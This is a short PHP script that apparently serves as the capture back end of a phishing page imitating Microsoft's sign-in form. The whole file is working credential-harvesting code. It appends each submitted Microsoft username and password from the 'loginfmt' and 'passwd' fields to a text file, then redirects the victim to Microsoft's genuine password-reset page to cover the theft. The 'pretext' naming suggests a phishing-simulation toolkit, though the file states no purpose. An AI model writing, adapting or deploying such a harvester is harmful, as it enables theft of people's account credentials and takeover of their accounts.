<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }


file_put_contents(pretext_data_dir() . "/usernames.txt", "Microsoft Username: " . $_POST['loginfmt'] . " Pass: " . $_POST['passwd'] . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://account.live.com/ResetPassword.aspx');
exit();
?>